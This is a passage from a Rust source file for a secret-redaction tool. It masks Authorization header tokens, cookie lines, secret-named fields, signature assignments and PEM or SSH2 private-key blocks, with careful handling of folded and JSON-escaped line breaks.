                    && (bytes.get(line_end + 1..line_end + 4) == Some(b"r\\n")
                        || matches!(bytes.get(line_end + 1), Some(b'n' | b'r')))
                {
                    break;
                }
                lbs += 1;
            } else {
                lbs = 0;
            }
            line_end += 1;
        }
        let cont_trimmed = text[content_start..line_end].trim_end_matches([' ', '\t']);
        if cont_indent == 0
            || cont_indent <= header_indent
            || cont_trimmed.is_empty()
            || line_starts_new_header_name(cont_trimmed)
        {
            let mut trim_end = i;
            while trim_end > val_start && matches!(bytes[trim_end - 1], b' ' | b'\t') {
                trim_end -= 1;
            }
            return trim_end;
        }
        bs = 0;
        i = content_start;
    }
    val_end
}

/// True when any obs-fold newline inside a `SCHEME_RULE` match is a genuine
/// folded continuation (indented deeper than the scheme's line and not a new
/// HTTP header like `  X-Api-Version: 2`).
fn is_valid_scheme_obs_fold(
    text: &str,
    scheme_start: usize,
    scheme_end: usize,
    prefix_end: usize,
    val_end: usize,
) -> bool {
    let sep = &text[scheme_end..prefix_end];
    if !sep.contains(['\r', '\n']) && !sep.contains("\\n") && !sep.contains("\\r") {
        return true;
    }
    trim_invalid_auth_obs_fold(text, scheme_start, scheme_end, val_end) == val_end
}

/// Strip leading horizontal whitespace, raw obs-fold line breaks, or JSON
/// `\r`/`\n`/`\t` escapes from an `Authorization` value, returning
/// `(stripped_leading, rest)`.
fn strip_leading_auth_ws(s: &str) -> (bool, &str) {
    let bytes = s.as_bytes();
    let mut i = 0usize;
    while i < bytes.len() {
        if matches!(bytes[i], b' ' | b'\t' | b'\r' | b'\n') {
            i += 1;
        } else if bytes[i] == b'\\' && matches!(bytes.get(i + 1), Some(b'r' | b'n' | b't')) {
            i += 2;
        } else {
            break;
        }
    }
    (i > 0, &s[i..])
}

/// Split an `Authorization` inner value into `(scheme, separator_to_emit, rest_trimmed)`,
/// supporting spaces, tabs, RFC 7230 obs-fold (`\r?\n[ \t]+` / JSON `\n\t`),
/// and percent-encoded / `+` separators (`Bearer%20`, `Bearer+`, `Basic%20`,
/// `Token%20`, Y11 / iter2-qa-23).
fn split_auth_scheme_and_token(inner: &str) -> Option<(&str, &str, &str)> {
    let (_, trimmed) = strip_leading_auth_ws(inner);
    let scheme_len = trimmed.bytes().take_while(u8::is_ascii_alphabetic).count();
    if scheme_len == 0 || scheme_len >= trimmed.len() {
        return None;
    }
    let scheme = &trimmed[..scheme_len];
    let after_scheme = &trimmed[scheme_len..];
    let (had_ws, after_ws) = strip_leading_auth_ws(after_scheme);
    if had_ws {
        let rest_trimmed = after_ws.trim();
        return (!rest_trimmed.is_empty()).then_some((scheme, " ", rest_trimmed));
    }
    if after_scheme.len() >= 3
        && after_scheme.as_bytes()[0] == b'%'
        && (after_scheme[1..3].eq_ignore_ascii_case("20")
            || after_scheme[1..3].eq_ignore_ascii_case("09"))
    {
        let sep = &after_scheme[..3];
        let rest_trimmed = after_scheme[3..].trim();
        return (!rest_trimmed.is_empty()).then_some((scheme, sep, rest_trimmed));
    }
    if let Some(rest) = after_scheme.strip_prefix('+') {
        let rest_trimmed = rest.trim();
        return (!rest_trimmed.is_empty()).then_some((scheme, "+", rest_trimmed));
    }
    None
}

/// Advance `end` across any immediately following HTTP obs-fold continuation
/// lines (raw `\r?\n` or JSON-escaped `\r?\n` followed by indentation strictly
/// greater than `header_indent`, non-empty, and not starting a new header or
/// closing JSON quote/delimiter). Tolerates trailing horizontal whitespace on
/// the current line immediately before the obs-fold break (Y11) and JSON `\t`
/// indentation on escaped continuation lines.
fn absorb_folded_header_continuations(text: &str, match_start: usize, mut end: usize) -> usize {
    let bytes = text.as_bytes();
    let header_indent = logical_line_indent_at(text, match_start);

    loop {
        if end >= bytes.len() {
            break;
        }
        // Skip optional trailing horizontal whitespace immediately preceding a
        // line break (e.g. `Authorization: Bearer \n\t<tok>`, Y11), without
        // advancing `end` unless a real continuation line follows.
        let mut probe = end;
        while probe < bytes.len() {
            if matches!(bytes[probe], b' ' | b'\t') {
                probe += 1;
            } else if bytes[probe] == b'\\' && bytes.get(probe + 1) == Some(&b't') {
                let mut bs = 0usize;
                let mut k = probe;
                while k > 0 && bytes[k - 1] == b'\\' {
                    bs += 1;
                    k -= 1;
                }
                if bs.is_multiple_of(2) {
                    probe += 2;
                } else {
                    break;
                }
            } else {
                break;
            }
        }
        if probe >= bytes.len() {
            break;
        }
        let (nl_end, escaped_nl) = if bytes[probe] == b'\r' && bytes.get(probe + 1) == Some(&b'\n')
        {
            (probe + 2, false)
        } else if matches!(bytes[probe], b'\r' | b'\n') {
            (probe + 1, false)
        } else if bytes[probe] == b'\\' {
            let mut bs = 0usize;
            let mut k = probe;
            while k > 0 && bytes[k - 1] == b'\\' {
                bs += 1;
                k -= 1;
            }
            if bs.is_multiple_of(2) {
                if bytes.get(probe + 1..probe + 4) == Some(b"r\\n") {
                    (probe + 4, true)
                } else if matches!(bytes.get(probe + 1), Some(b'n' | b'r')) {
                    (probe + 2, true)
                } else {
                    break;
                }
            } else {
                break;
            }
        } else {
            break;
        };

        let (cont_indent, i) = count_continuation_indent(bytes, nl_end, escaped_nl);
        if cont_indent == 0 || cont_indent <= header_indent || i >= bytes.len() {
            break;
        }
        // Find end of this continuation line.
        let mut line_end = i;
        let mut bs = 0usize;
        while line_end < bytes.len() {
            let b = bytes[line_end];
            if matches!(b, b'\r' | b'\n') {
                break;
            }
            if escaped_nl && b == b'"' && bs.is_multiple_of(2) {
                break;
            }
            if b == b'\\' {
                if bs.is_multiple_of(2)
                    && (bytes.get(line_end + 1..line_end + 4) == Some(b"r\\n")
                        || matches!(bytes.get(line_end + 1), Some(b'n' | b'r')))
                {
                    break;
                }
                bs += 1;
            } else {
                bs = 0;
            }
            line_end += 1;
        }
        let trimmed = text[i..line_end].trim_end_matches([' ', '\t']);
        if trimmed.is_empty()
            || line_starts_new_header_name(trimmed)
            || trimmed.starts_with(['"', '}', ']'])
        {
            break;
        }
        end = line_end;
    }
    end
}

fn mask_cookie_lines_with_folds(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut copied = 0usize;
    let mut pos = 0usize;
    while pos < text.len()
        && let Some(caps) = COOKIE_LINE_RULE.captures_at(text, pos)
    {
        let whole = caps.get(0).expect("cookie line match");
        let prefix = caps.get(1).expect("cookie prefix");
        let end = absorb_folded_header_continuations(text, whole.start(), whole.end());
        out.push_str(&text[copied..prefix.end()]);
        out.push_str(MASK);
        copied = end;
        pos = advance_pos_boundary(text, pos, end);
    }
    if copied == 0 {
        return text.to_owned();
    }
    out.push_str(&text[copied..]);
    out
}

/// Inspect a `==` / `===` comparison's RHS in `text` starting at `val_start`
/// (`raw_val` begins with `=`). Returns `Some((rhs_start, rhs_end, replacement))`
/// if the RHS is secret-shaped (V4-H7) and should be masked while preserving
/// `==`, or `None` if it is benign (in which case callers advance to
/// `val_start + eq_len` so FB-R2 chained assignments are still matched).
fn comparison_secret_replacement(
    text: &str,
    val_start: usize,
    raw_val: &str,
    operators: Operators,
    is_auth: bool,
) -> (usize, Option<(usize, usize, String)>) {
    let eq_len = raw_val.bytes().take_while(|&b| b == b'=').count().max(1);
    let after_eq = val_start + eq_len;
    let Some((rhs_start, rhs_end)) = crate::scan_view::comparison_rhs_value_span(text, after_eq)
    else {
        return (after_eq, None);
    };
    let rhs = &text[rhs_start..rhs_end];
    let (open, inner, close, single_quoted) = split_value_quotes(rhs);
    if is_auth
        && open.is_empty()
        && ["bearer", "basic", "digest", "token", "negotiate", "ntlm"]
            .iter()
            .any(|s| inner.eq_ignore_ascii_case(s))
    {
        if let Some((tok_start, tok_end)) =
            crate::scan_view::comparison_rhs_value_span(text, rhs_end)
        {
            let tok_raw = &text[tok_start..tok_end];
            let (t_open, t_inner, t_close, t_sq) = split_value_quotes(tok_raw);
            if crate::scan_view::is_comparison_secret_value(t_inner)
                && (operators == Operators::Mask
                    || !crate::judge_mask::contains_shell_expression(t_inner, t_sq))
            {
                let masked = match operators {
                    Operators::Mask => MASK.to_owned(),
                    Operators::Keep => file_mask(t_inner),
                };
                let rep = if operators == Operators::Mask && t_open.is_empty() {
                    masked
                } else {
                    format!("{t_open}{masked}{t_close}")
                };
                return (after_eq, Some((tok_start, tok_end, rep)));
            }
        }
        return (after_eq, None);
    }
    if is_auth
        && let Some((scheme, rest)) = inner.split_once([' ', '\t'])
        && scheme.chars().all(|c| c.is_ascii_alphabetic())
    {
        let rest_trimmed = rest.trim();
        if crate::scan_view::is_comparison_secret_value(rest_trimmed)
            && (operators == Operators::Mask
                || !crate::judge_mask::contains_shell_expression(rest_trimmed, single_quoted))
        {
            let masked = match operators {
                Operators::Mask => MASK.to_owned(),
                Operators::Keep => file_mask(rest_trimmed),
            };
            return (
                after_eq,
                Some((
                    rhs_start,
                    rhs_end,
                    format!("{open}{scheme} {masked}{close}"),
                )),
            );
        }
        return (after_eq, None);
    }
    if crate::scan_view::is_comparison_secret_value(inner)
        && (operators == Operators::Mask
            || !crate::judge_mask::contains_shell_expression(inner, single_quoted))
    {
        let masked = match operators {
            Operators::Mask => MASK.to_owned(),
            Operators::Keep => file_mask(inner),
        };
        let rep = if operators == Operators::Mask && open.is_empty() {
            masked
        } else if open == "\\\"" {
            format!("\\\"{masked}\\\"")
        } else if operators == Operators::Mask {
            masked
        } else {
            format!("{open}{masked}{close}")
        };
        return (after_eq, Some((rhs_start, rhs_end, rep)));
    }
    (after_eq, None)
}

fn mask_auth_headers_resumable(text: &str, operators: Operators) -> String {
    let mut out = String::with_capacity(text.len());
    let mut copied = 0usize;
    let mut pos = 0usize;
    while pos < text.len()
        && let Some(caps) = AUTH_HEADER_RULE.captures_at(text, pos)
    {
        let whole = caps.get(0).expect("auth match");
        let prefix_m = caps.get(1).expect("auth prefix");
        let val_m = caps.get(2).expect("auth val");
        let prefix = prefix_m.as_str();
        let eff_val_end =
            trim_invalid_auth_obs_fold(text, whole.start(), val_m.start(), val_m.end());
        if eff_val_end <= val_m.start() {
            pos = advance_pos_boundary(text, pos, val_m.start());
            continue;
        }
        let raw_val = &text[val_m.start()..eff_val_end];
        if crate::scan_view::is_comparison_assignment(prefix, raw_val) {
            let (after_eq, secret_rep) =
                comparison_secret_replacement(text, val_m.start(), raw_val, operators, true);
            if let Some((rs, re, rep)) = secret_rep {
                out.push_str(&text[copied..rs]);
                out.push_str(&rep);
                copied = re;
                pos = advance_pos_boundary(text, pos, re);
            } else {
                pos = advance_pos_boundary(text, pos, after_eq);
            }
            continue;
        }
        let (had_lead_ws, core_val) = strip_leading_auth_ws(raw_val);
        let (open, inner, close, single_quoted) = split_value_quotes(core_val);
        if inner.trim().is_empty() || crate::secret_corpus::is_redaction_marker(inner.trim()) {
            pos = advance_pos_boundary(text, pos, eff_val_end);
            continue;
        }
        // Y11 idempotency: `AUTH_HEADER_RULE`'s bare value class excludes `<`,
        // so on a second pass `"Authorization: Bearer <redacted>"` matches
        // `"Bearer"` alone immediately before `<redacted>`. Preserve an
        // already-redacted scheme header instead of re-masking `"Bearer"`.
        if open.is_empty() && inner.bytes().all(|b| b.is_ascii_alphabetic()) {
            let rem = &text[eff_val_end..];
            let after_sep = if let Some(rest) = rem.strip_prefix("%20") {
                Some(rest)
            } else if let Some(rest) = rem.strip_prefix("%09") {
                Some(rest)
            } else if let Some(rest) = rem.strip_prefix('+') {
                Some(rest)
            } else {
                let stripped = rem.trim_start_matches([' ', '\t']);
                (stripped.len() < rem.len()).then_some(stripped)
            };
            if let Some(after_sep) = after_sep {
                let next_tok = after_sep
                    .split(|c: char| {
                        c.is_whitespace() || matches!(c, '"' | '\'' | ',' | ';' | '}' | ')' | ']')
                    })
                    .next()
                    .unwrap_or("");
                let rest_after_tok = &after_sep[next_tok.len()..];
                let has_folded_continuation = rest_after_tok.starts_with("\r\n ")
                    || rest_after_tok.starts_with("\r\n\t")
                    || rest_after_tok.starts_with("\n ")
                    || rest_after_tok.starts_with("\n\t")
                    || rest_after_tok.starts_with("\\r\\n ")
                    || rest_after_tok.starts_with("\\r\\n\\t")
                    || rest_after_tok.starts_with("\\n ")
                    || rest_after_tok.starts_with("\\n\\t")
                    || (operators == Operators::Mask
                        && open.is_empty()
                        && absorb_folded_header_continuations(text, whole.start(), eff_val_end)
                            > eff_val_end);
                if crate::secret_corpus::is_redaction_marker(next_tok) && !has_folded_continuation {
                    pos = advance_pos_boundary(text, pos, eff_val_end);
                    continue;
                }
            }
        }
        if operators == Operators::Keep
            && (blank_quoted(core_val)
                || crate::judge_mask::contains_shell_expression(inner, single_quoted)
                || crate::secret_corpus::is_judge_regex_value_fragment(
                    inner,
                    !open.is_empty(),
                    &text[eff_val_end..],
                ))
        {
            pos = advance_pos_boundary(text, pos, val_m.start());
            continue;
        }
        let fold_end = if operators == Operators::Mask && open.is_empty() {
            absorb_folded_header_continuations(text, whole.start(), eff_val_end)
        } else {
            eff_val_end
        };
        let sep_pad = if had_lead_ws && !prefix.ends_with([' ', '\t']) {
            " "
        } else {
            ""
        };
        if let Some((scheme, sep_out, rest_trimmed)) = split_auth_scheme_and_token(inner) {
            if crate::secret_corpus::is_redaction_marker(rest_trimmed) {
                pos = advance_pos_boundary(text, pos, fold_end);
                continue;
            }
            if operators == Operators::Keep
                && (crate::judge_mask::contains_shell_expression(rest_trimmed, single_quoted)
                    || crate::secret_corpus::is_scheme_regex_or_placeholder(rest_trimmed))
            {
                pos = advance_pos_boundary(text, pos, val_m.start());
                continue;
            }
            let masked = match operators {
                Operators::Mask => MASK.to_owned(),
                Operators::Keep => file_mask(rest_trimmed),
            };
            out.push_str(&text[copied..whole.start()]);
            out.push_str(&format!(
                "{prefix}{sep_pad}{open}{scheme}{sep_out}{masked}{close}"
            ));
            copied = fold_end;
            pos = advance_pos_boundary(text, pos, fold_end);
            continue;
        }
        let masked = match operators {
            Operators::Mask => MASK.to_owned(),
            Operators::Keep => file_mask(core_val),
        };
        out.push_str(&text[copied..whole.start()]);
        if operators == Operators::Mask {
            out.push_str(&format!("{prefix}{sep_pad}{open}{masked}{close}"));
        } else {
            out.push_str(&format!("{prefix}{sep_pad}{masked}"));
        }
        copied = fold_end;
        pos = advance_pos_boundary(text, pos, fold_end);
    }
    if copied == 0 {
        return text.to_owned();
    }
    out.push_str(&text[copied..]);
    out
}

fn mask_secret_fields_resumable(text: &str, operators: Operators) -> String {
    let mut scan = QuoteScan::default();
    let secret_rule = match operators {
        Operators::Mask => &*SECRET_FIELD_RULE,
        Operators::Keep => &*SECRET_FIELD_RULE_KEEP,
    };
    let mut out = String::with_capacity(text.len());
    let mut copied = 0usize;
    let mut pos = 0usize;
    while pos < text.len()
        && let Some(caps) = secret_rule.captures_at(text, pos)
    {
        let whole = caps.get(0).expect("secret field match");
        let prefix_m = caps.get(1).expect("secret field prefix");
        let key_m = caps.get(2).expect("secret field key");
        let val_m = caps.get(3).expect("secret field val");
        let prefix = prefix_m.as_str();
        let key = key_m.as_str();
        let raw_val = val_m.as_str();
        if crate::scan_view::is_comparison_assignment(prefix, raw_val) {
            if should_skip_secret_field_key(key)
                || (operators == Operators::Keep
                    && crate::secret_corpus::is_excluded_judge_name(key))
            {
                let eq_len = raw_val.bytes().take_while(|&b| b == b'=').count().max(1);
                pos = advance_pos_boundary(text, pos, val_m.start() + eq_len);
                continue;
            }
            let (after_eq, secret_rep) =
                comparison_secret_replacement(text, val_m.start(), raw_val, operators, false);
            if let Some((rs, re, rep)) = secret_rep {
                out.push_str(&text[copied..rs]);
                out.push_str(&rep);
                copied = re;
                pos = advance_pos_boundary(text, pos, re);
            } else {
                // FB-R2: advance only past `==` / `===` so chained assignments
                // like `password==token=synSecret` and `API_KEYS==x,api_key=synSecret`
                // are matched and masked on the next iteration.
                pos = advance_pos_boundary(text, pos, after_eq);
            }
            continue;
        }
        if should_skip_secret_field_key(key) {
            pos = advance_pos_boundary(text, pos, val_m.start());
            continue;
        }
        let core_val = strip_leading_bs_continuations(raw_val);
        let (open, inner, _, single_quoted) = split_value_quotes(core_val);
        let quoted = !open.is_empty();
        let (effective_inner, trailing_parens) = if quoted {
            (inner, "")
        } else {
            crate::judge_mask::trim_unbalanced_trailing_parens(inner)
        };
        if crate::secret_corpus::is_redaction_marker(effective_inner) {
            pos = advance_pos_boundary(text, pos, whole.end());
            continue;
        }
        let replacement = match operators {
            Operators::Mask => Some(format!("{prefix}{MASK}")),
            Operators::Keep => {
                let val_end = val_m.end();
                let trailing = &text[val_end - trailing_parens.len()..];
                let effective_raw = &core_val[..core_val.len() - trailing_parens.len()];
                if blank_quoted(core_val)
                    || effective_inner.is_empty()
                    || crate::secret_corpus::is_excluded_judge_name(key)
                    || crate::secret_corpus::looks_like_path_or_url(effective_inner)
                    || crate::judge_mask::contains_shell_expression(effective_inner, single_quoted)
                    || crate::judge_mask::is_benign_python_prefixed_literal(effective_raw)
                    || crate::secret_corpus::is_judge_regex_value_fragment(
                        effective_inner,
                        quoted,
                        trailing,
                    )
                    || (!quoted
                        && crate::judge_mask::is_code_expression_rhs(effective_inner, trailing))
                {
                    None
                } else if holds_operator(effective_raw) {
                    let value_at = whole.start() + prefix.len() + (raw_val.len() - core_val.len());
                    if opens_at_closing_quote(&mut scan, text, value_at, effective_raw) {
                        None
                    } else {
                        Some(format!(
                            "{prefix}{}{trailing_parens}",
                            mask_segments(effective_raw)
                        ))
                    }
                } else {
                    Some(format!("{prefix}{MASK}{trailing_parens}"))
                }
            }
        };
        if let Some(rep) = replacement {
            out.push_str(&text[copied..whole.start()]);
            out.push_str(&rep);
            copied = whole.end();
            pos = advance_pos_boundary(text, pos, whole.end());
        } else {
            pos = advance_pos_boundary(text, pos, val_m.start());
        }
    }
    if copied == 0 {
        return text.to_owned();
    }
    out.push_str(&text[copied..]);
    out
}

/// Mask line-start `sig=<token>` / `signature=<token>` assignments (V2-H4).
fn mask_line_start_signatures(text: &str, operators: Operators) -> String {
    let mut out = String::with_capacity(text.len());
    let mut copied = 0usize;
    let mut pos = 0usize;
    while pos < text.len()
        && let Some(caps) = LINE_START_SIG_RULE.captures_at(text, pos)
    {
        let whole = caps.get(0).expect("sig match");
        let prefix_m = caps.get(1).expect("sig prefix");
        let val_m = caps.get(2).expect("sig val");
        let prefix = prefix_m.as_str();
        let raw_val = val_m.as_str();
        if crate::scan_view::is_comparison_assignment(prefix, raw_val) {
            let (after_eq, secret_rep) =
                comparison_secret_replacement(text, val_m.start(), raw_val, operators, false);
            if let Some((rs, re, rep)) = secret_rep {
                out.push_str(&text[copied..rs]);
                out.push_str(&rep);
                copied = re;
                pos = advance_pos_boundary(text, pos, re);
            } else {
                pos = advance_pos_boundary(text, pos, after_eq);
            }
            continue;
        }
        let core_val = strip_leading_bs_continuations(raw_val);
        let (open, inner, _, single_quoted) = split_value_quotes(core_val);
        if !is_signature_token_value(inner) {
            pos = advance_pos_boundary(text, pos, val_m.start());
            continue;
        }
        if operators == Operators::Keep
            && (blank_quoted(core_val)
                || crate::judge_mask::contains_shell_expression(inner, single_quoted)
                || crate::secret_corpus::is_judge_regex_value_fragment(
                    inner,
                    !open.is_empty(),
                    &text[val_m.end()..],
                ))
        {
            pos = advance_pos_boundary(text, pos, val_m.start());
            continue;
        }
        let masked = match operators {
            Operators::Mask => {
                if open == "\\\"" {
                    format!("\\\"{MASK}\\\"")
                } else {
                    MASK.to_owned()
                }
            }
            Operators::Keep => file_mask(core_val),
        };
        out.push_str(&text[copied..whole.start()]);
        out.push_str(prefix);
        out.push_str(&masked);
        copied = whole.end();
        pos = advance_pos_boundary(text, pos, whole.end());
    }
    if copied == 0 {
        return text.to_owned();
    }
    out.push_str(&text[copied..]);
    out
}

static PEM_BEGIN_LINE_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r"-----BEGIN(?:(?:",
        pem_armor_ws!(),
        r")[A-Z0-9]+){0,4}",
        pem_armor_ws!(),
        r"PRIVATE",
        pem_armor_ws!(),
        r"KEY(?:",
        pem_armor_ws!(),
        r"BLOCK)?-----|----",
        pem_armor_ws!(),
        r"BEGIN",
        pem_armor_ws!(),
        r"SSH2",
        pem_armor_ws!(),
        r"(?:ENCRYPTED(?:",
        pem_armor_ws!(),
        r"PRIVATE)?|PRIVATE)",
        pem_armor_ws!(),
        r"KEY",
        pem_armor_ws!(),
        r"----",
    ))
    .expect("static pem begin line regex")
});

static PEM_END_LINE_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r"-----END(?:(?:",
        pem_armor_ws!(),
        r")[A-Z0-9]+){0,4}",
        pem_armor_ws!(),
        r"PRIVATE",
        pem_armor_ws!(),
        r"KEY(?:",
        pem_armor_ws!(),
        r"BLOCK)?-----|----",
        pem_armor_ws!(),
        r"END",
        pem_armor_ws!(),
        r"SSH2",
        pem_armor_ws!(),
        r"(?:ENCRYPTED(?:",
        pem_armor_ws!(),
        r"PRIVATE)?|PRIVATE)",
        pem_armor_ws!(),
        r"KEY",
        pem_armor_ws!(),
        r"----",
    ))
    .expect("static pem end line regex")
});

const MAX_WRAPPED_PEM_ARMOR_BYTES: usize = 160;

fn normalize_pem_label_words(raw: &str) -> String {
    let mut out = String::with_capacity(raw.len());
    let bytes = raw.as_bytes();
    let mut i = 0usize;
    let mut need_space = false;
    while i < bytes.len() {
        if bytes[i] == b'\\' && matches!(bytes.get(i + 1), Some(b'r' | b'n' | b't')) {
            if !out.is_empty() {
                need_space = true;
            }
            i += 2;
            continue;
        }
        if matches!(bytes[i], b' ' | b'\t' | b'\r' | b'\n') {
            if !out.is_empty() {
                need_space = true;
            }
            i += 1;
            continue;
        }
        if need_space {
            out.push(' ');
            need_space = false;
        }
        out.push((bytes[i] as char).to_ascii_uppercase());
        i += 1;
    }
    out
}

/// Extract the canonical normalized armor label from a `PEM_BEGIN_LINE_RE` or
/// `PEM_END_LINE_RE` match (e.g. `"RSA PRIVATE KEY"`, `"OPENSSH PRIVATE KEY"`,
/// `"SSH2 ENCRYPTED KEY"`), collapsing raw/JSON-escaped wrapped whitespace so
/// `FB2-06` pairs BEGIN and END markers strictly by label.
fn extract_pem_armor_label(marker: &str) -> Option<String> {
    if let Some(rest) = marker
        .strip_prefix("-----BEGIN")
        .or_else(|| marker.strip_prefix("-----END"))
        .and_then(|s| s.strip_suffix("-----"))
    {
        let norm = normalize_pem_label_words(rest);
        return (!norm.is_empty()).then_some(norm);
    }
    if let Some(rest) = marker
        .strip_prefix("----")
        .and_then(|s| s.strip_suffix("----"))
    {
        let norm = normalize_pem_label_words(rest);
        let label = norm
            .strip_prefix("BEGIN ")
            .or_else(|| norm.strip_prefix("END "))
            .unwrap_or(&norm);
        return (!label.is_empty()).then_some(label.to_owned());
    }
    None
}

static PEM_HEADER_LINE_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"^(?:Proc-Type:[ \t]*[0-9]+,[A-Z-]+|DEK-Info:[ \t]*[A-Za-z0-9-]+(?:,[0-9A-Fa-f]+)?)$",
    )
    .expect("static pem header line regex")
});

fn is_pem_comment_line(trimmed: &str) -> bool {
    trimmed.starts_with('#')
        || trimmed.starts_with("//")
        || trimmed.starts_with("Comment:")
        || trimmed.starts_with("Version:")
}

/// Split `text` into logical lines across raw (`\r\n`/`\n`/`\r`) and
/// JSON-escaped (`\r\n`/`\n`) breaks, returning `(start, content_end, next_start)`.
fn next_pem_logical_line(text: &str, pos: usize) -> (usize, usize, usize) {
    let bytes = text.as_bytes();
    let mut i = pos;
    let mut backslashes = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'\r' {
            let next = if bytes.get(i + 1) == Some(&b'\n') {
                i + 2
            } else {
                i + 1
            };
            return (pos, i, next);
        }
        if bytes[i] == b'\n' {
            return (pos, i, i + 1);
        }
        if bytes[i] == b'\\' {
            if backslashes.is_multiple_of(2) {
                if bytes.get(i + 1..i + 4) == Some(b"r\\n") {
                    return (pos, i, i + 4);
                }
                if bytes.get(i + 1) == Some(&b'n') {
                    return (pos, i, i + 2);
                }
            }
            backslashes += 1;
        } else {
            backslashes = 0;
        }
        i += 1;
    }
    (pos, bytes.len(), bytes.len())
}

/// Collect spans for PEM blocks that contain comment lines (`# ...`, `// ...`,
/// `Comment: ...`, `Version: ...`) alongside genuine strict PEM base64 lines
/// (X11). Blocks without comments or without strict base64 lines are left
/// untouched for `private_key_block` so prose/fake PEM blocks stay intact.
fn collect_pem_comment_block_spans(text: &str, operators: Operators) -> Vec<(usize, usize)> {
    if !((text.contains("-----") && text.contains("PRIVATE") && text.contains("KEY"))
        || (text.contains("----") && text.contains("SSH2") && text.contains("KEY")))
    {
        return Vec::new();
    }
    let mut spans = Vec::new();
    let mut search = 0usize;
    while search < text.len()
        && let Some(begin_m) = PEM_BEGIN_LINE_RE.find_at(text, search)
    {
        let (_, first_end, mut cur) = next_pem_logical_line(text, begin_m.end());
        if cur == first_end {
            search = begin_m.end();
            continue;
        }
        let mut saw_comment = false;
        let mut comment_has_shell_op = false;
        let mut b64_spans: Vec<(usize, usize)> = Vec::new();
        let mut last_b64_end: Option<usize> = None;
        let mut closed_end: Option<usize> = None;
        let mut hit_non_pem = false;
        let mut lines_read = 0usize;
        while cur < text.len() && lines_read < 512 {
            lines_read += 1;
            let (ls, le, next) = next_pem_logical_line(text, cur);
            let raw = &text[ls..le];
            let trimmed = raw.trim_matches([' ', '\t']);
            if raw.contains("-----BEGIN") || raw.contains("----") {
                let win_end = text.floor_char_boundary(
                    text.len()
                        .min(le.saturating_add(MAX_WRAPPED_PEM_ARMOR_BYTES)),
                );
                if let Some(nested_m) = PEM_BEGIN_LINE_RE.find(&text[ls..win_end])
                    && nested_m.start() < raw.len()
                {
                    break;
                }
            }
            if raw.contains("-----END") || raw.contains("----") {
                let win_end = text.floor_char_boundary(
                    text.len()
                        .min(le.saturating_add(MAX_WRAPPED_PEM_ARMOR_BYTES)),
                );
                if let Some(end_m) = PEM_END_LINE_RE.find(&text[ls..win_end])
                    && end_m.start() < raw.len()
                {
                    closed_end = Some(ls + end_m.end());
                    break;
                }
            }
            if trimmed.is_empty() || PEM_HEADER_LINE_RE.is_match(trimmed) {
                if next == cur {
                    break;
                }
                cur = next;
                continue;
            }
            if is_pem_comment_line(trimmed) {
                saw_comment = true;
                if holds_operator(trimmed)
                    || crate::judge_mask::contains_shell_expression(trimmed, false)
                {
                    comment_has_shell_op = true;
                }
                if next == cur {
                    break;
                }
                cur = next;
                continue;
            }
            if crate::private_key_block::is_strict_pem_base64_line(raw, !b64_spans.is_empty()) {
                b64_spans.push((ls, le));
                last_b64_end = Some(le);
                if next == cur {
                    break;
                }
                cur = next;
                continue;
            }
            hit_non_pem = true;
            break;
        }
        if saw_comment && !b64_spans.is_empty() {
            if let Some(end_abs) = closed_end
                && !hit_non_pem
            {
                if operators == Operators::Mask || !comment_has_shell_op {
                    spans.push((begin_m.start(), end_abs));
                } else {
                    spans.extend(b64_spans);
                }
                search = end_abs;
                continue;
            } else if let Some(b64_end) = last_b64_end {
                if operators == Operators::Mask || !comment_has_shell_op {
                    spans.push((begin_m.start(), b64_end));
                } else {
                    spans.extend(b64_spans);
                }
                search = b64_end;
                continue;
            }
        }
        search = begin_m.end();
    }
    spans
}

fn mask_pem_blocks_with_comments(text: &str, operators: Operators) -> String {
    let mut spans = collect_pem_comment_block_spans(text, operators);
    if spans.is_empty() {
        return text.to_owned();
    }
    spans.sort_unstable();
    replace_sorted_spans(text, spans, MASK)
}

/// Collect spans for standalone `-----END ... PRIVATE KEY-----` / SSH2 END
/// footers (those with no preceding unmatched standalone `BEGIN` marker of the
/// matching armor label, FB2-06), along with any immediately preceding strict
/// PEM base64 lines (X11). Supports single-line and bounded wrapped armor.
fn collect_standalone_pem_end_spans(text: &str) -> Vec<(usize, usize)> {
    if !(text.contains("-----END")
        || (text.contains("----") && text.contains("END") && text.contains("SSH2")))
    {
        return Vec::new();
    }
    let mut lines: Vec<(usize, usize)> = Vec::new();
    let mut pos = 0usize;
    while pos < text.len() {
        let (ls, le, next) = next_pem_logical_line(text, pos);
        lines.push((ls, le));
        if next == pos {
            break;
        }
        pos = next;
    }
    let mut spans = Vec::new();
    let mut unmatched_begins: Vec<String> = Vec::new();
    let mut idx = 0usize;
    while idx < lines.len() {
        let (ls, le) = lines[idx];
        let line = &text[ls..le];
        if line.contains("-----BEGIN") || line.contains("----") {
            let win_end = text.floor_char_boundary(
                text.len()
                    .min(le.saturating_add(MAX_WRAPPED_PEM_ARMOR_BYTES)),
            );
            if let Some(begin_m) = PEM_BEGIN_LINE_RE.find(&text[ls..win_end])
                && begin_m.start() < line.len()
            {
                let abs_end = ls + begin_m.end();
                let mut end_idx = idx;
                while end_idx + 1 < lines.len() && lines[end_idx].1 < abs_end {
                    end_idx += 1;
                }
                let standalone_begin = line[..begin_m.start()].trim().is_empty()
                    && abs_end <= lines[end_idx].1
                    && text[abs_end..lines[end_idx].1].trim().is_empty();
                if standalone_begin && let Some(label) = extract_pem_armor_label(begin_m.as_str()) {
                    unmatched_begins.push(label);
                    idx = end_idx + 1;
                    continue;
                }
            }
        }
        if line.contains("-----END") || line.contains("----") {
            let win_end = text.floor_char_boundary(
                text.len()
                    .min(le.saturating_add(MAX_WRAPPED_PEM_ARMOR_BYTES)),
            );
            if let Some(end_m) = PEM_END_LINE_RE.find(&text[ls..win_end])
                && end_m.start() < line.len()
            {
                let abs_end = ls + end_m.end();
                let mut end_idx = idx;
                while end_idx + 1 < lines.len() && lines[end_idx].1 < abs_end {
                    end_idx += 1;
                }
                let standalone_end = line[..end_m.start()].trim().is_empty()
                    && abs_end <= lines[end_idx].1
                    && text[abs_end..lines[end_idx].1].trim().is_empty();
                if !standalone_end {
                    idx += 1;
                    continue;
                }
                if let Some(end_label) = extract_pem_armor_label(end_m.as_str())
